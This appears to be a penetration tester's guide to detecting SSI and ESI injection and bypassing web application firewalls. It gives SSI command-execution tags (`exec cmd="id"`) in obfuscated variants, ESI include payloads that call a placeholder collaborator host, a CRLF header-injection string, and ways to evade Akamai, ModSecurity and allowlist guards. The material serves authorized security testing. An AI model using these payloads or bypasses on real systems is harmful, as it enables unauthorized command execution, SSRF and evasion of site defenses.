# Detection, Fingerprinting & WAF / Filter Bypass

Getting detection right is most of the battle: SSI and ESI both *reflect* harmlessly and only
*execute* under the right conditions, so the gap between "my tag echoed back" and "a processor
ran it" is where false positives (and wasted payloads) live. Legend: `‹…›` placeholder · `▸`
technique · `⚑` gotcha · `★` high-signal.

---

## 1. Tier identification — is it SSI, ESI, or both?

Read the **response and infra headers** before any payload:

| Signal | Points to |
|---|---|
| `.shtml`/`.shtm`/`.stm` URL; `Server: Apache`/`LiteSpeed`; `X-Powered-By` templating | **SSI** at origin |
| `Surrogate-Control`, `Surrogate-Capability` | **ESI**-aware surrogate in path |
| `X-Cache: HIT/MISS`, `Age`, `X-Cache-Hits` | A cache (ESI candidate) |
| `Via: 1.1 varnish` / `Via: ... (squid)` / `Via: ApacheTrafficServer` | Named ESI engine |
| `X-Served-By`, `X-Timer`, `Fastly-*` | Fastly |
| `X-Akamai-*`, `Akamai-*`, `X-Check-Cacheable` | Akamai |
| `X-Cache-Lookup`, `X-Squid-*` | Squid |

⚑ Origin SSI and edge ESI can **both** be present. Fingerprint and test each tier separately —
an SSI miss doesn't mean the edge won't eat ESI, and vice-versa.

---

## 2. SSI detection (origin)

**▸ Non-destructive parse confirm ★.**
```
<!--#echo var="DATE_LOCAL"-->
```
- Raw response shows a **date** where your tag was → SSI parsed it.
- Raw response shows the **literal** `<!--#echo var="DATE_LOCAL"-->` → reflection only.

**▸ Error-string confirm.** A failed directive emits `[an error occurred while processing this
directive]` (or your `config errmsg`). Seeing that = the parser executed.
```
<!--#config errmsg="SSI-‹CANARY›"--><!--#include virtual="/nope-‹CANARY›"-->
```

**▸ Engine discrimination.** `exec` present → Apache/IIS/LiteSpeed full SSI. `exec` dead but
`echo`/`include` live → `IncludesNOEXEC` or **nginx** (nginx has no `exec`). nginx uses a
slightly different syntax tolerance (`<!--# echo var="..." -->`).

⚑ Always read the **raw** body. Browsers hide HTML comments, so the rendered page can't tell
interpreted from reflected.

---

## 3. ESI detection (surrogate)

**▸ ESI comment probe ★.** Content *inside* an ESI comment is processed when ESI is on and
hidden when off; a normal comment is always hidden in render but **stays in source**.
```
x<!--esi-->y        → ESI on: body shows "xy" (marker consumed)
```
Diff the raw source of `x<!--esi-->y` against `x<!-- -->y`.

**▸ `esi:remove` inverse probe.** Inside shows **only when ESI is NOT processed**.
```
<esi:remove>ESI-OFF-‹CANARY›</esi:remove>
```
Marker gone = processed. Marker present = not processed. Clean, unambiguous, no side effect.

**▸ Blind include callback ★.** The most reliable positive on silent engines.
```
<esi:include src="http://‹COLLAB›.oast.site/esi-hit"/>
```
A DNS/HTTP hit on your collaborator = ESI include live (and you already have SSRF). Use a
unique sub-label per injection point so a hit tells you exactly which parameter fired.

**▸ Capability discrimination.**
- `<esi:vars>$(HTTP_USER_AGENT)</esi:vars>` reflects your UA → engine supports **vars**
  (Squid/Akamai/Oracle/ATS/NodeJS esi), **not** Varnish/Fastly/nodesi.
- Cookie readable? `<esi:vars>$(HTTP_HEADER{Cookie})</esi:vars>` — empty on ATS.
- XSLT? only Akamai/Oracle/some ATS honor `dca="xslt"`.
- Combine with the `Via`/CDN headers (§1) to name the engine.

---

## 4. Forcing ESI on when the origin didn't opt in

Some engines only process ESI when the response carries `Surrogate-Control: content="ESI/1.0"`.
If you can **inject a response header** (CRLF injection, a header-reflection bug, or an
upstream you control), add it to turn on parsing:
```
‹injpoint›%0d%0aSurrogate-Control:%20content="ESI/1.0"
```
⚑ This converts a plain reflected-body issue into ESI injection — a real escalation. Note it
explicitly in the report (the two bugs compound).

---

## 5. WAF / app-filter / mitigation bypass

### 5a. SSI directive obfuscation
- **Spacing/quoting variants** `mod_include` tolerates:
  ```
  <!--#exec cmd="id"-->   <!--#exec    cmd = 'id' -->   <!--#exec cmd=id-->(some builds)
  ```
- **Split across reflections ★** — two params the page concatenates into one tag:
  ```
  a = <!--#exec cmd="        b = id"-->
  ```
- **Encode past the app, decode at the processor** — store URL/entity-encoded, let the handler
  decode:
  ```
  %3C!--%23exec%20cmd=%22id%22--%3E
  ```

### 5b. ESI tag obfuscation
- **Casing** (XML lenient, WAF regex strict): `<ESI:Include SRC="...">`, `<esi:InClUdE ...>`.
- **Attribute whitespace**: `<esi:include   src = "http://‹COLLAB›/"  />`.
- **Comment smuggling** `<!--esi ...-->` hides the real tag from comment-skipping scanners:
  ```
  <!--esi <esi:include src="http://‹COLLAB›/"/> -->
  ```
- **Split across reflections ★** (same idea as SSI): `p1=<esi:include src="http://‹COLLAB›/`,
  `p2="/>`.
- **`esi:vars` to smuggle XSS** — the app blocks `<script>` but not
  `<esi:vars>$(QUERY_STRING)</esi:vars>`; the script arrives in `QUERY_STRING`.

### 5c. Vendor guards
- **Akamai `detect_injection`** strips attacker ESI. Evade with vendor-specific tags,
  `<!--esi-->` wrapping, split-tag (H3), or by targeting a **different surrogate** in a
  multi-tier chain that lacks the guard.
- **Host allowlist** (Fastly/Varnish/nodesi): chain an **open redirect on an allowed backend**
  for SSRF; you still can't `include` arbitrary hosts directly.
- **OWASP CRS / ModSecurity** flags `<esi:` and `<!--#`: use casing, splitting, comment
  smuggling, or move the payload into a **header** the ruleset doesn't inspect for these
  tokens (`User-Agent`, `Referer`, `X-Forwarded-*`) that later reflects into an ESI/SSI page.

### 5d. General evasion discipline
- Learn the filter one token at a time (does it block `<esi`, `esi:`, `$(`, `#exec`, `#include`?).
- Prefer a **non-destructive confirm** (`esi:remove`/`<!--esi-->`/`DATE_LOCAL`) through the
  filter first; only escalate once you know what survives.

---

## 6. False-positive checklist (do not report until all true)

- [ ] You read the **raw** response, not the rendered page.
- [ ] The directive was **consumed/transformed** (output substituted, or marker vanished),
      not echoed literally.
- [ ] For ESI: a **collaborator hit** or clear comment-vanish confirms *processing*, not just
      reflection.
- [ ] You identified the **tier** (origin SSI vs edge ESI) and, for ESI, the **engine**.
- [ ] Impact payload used your **own** callback host and minimal scope.
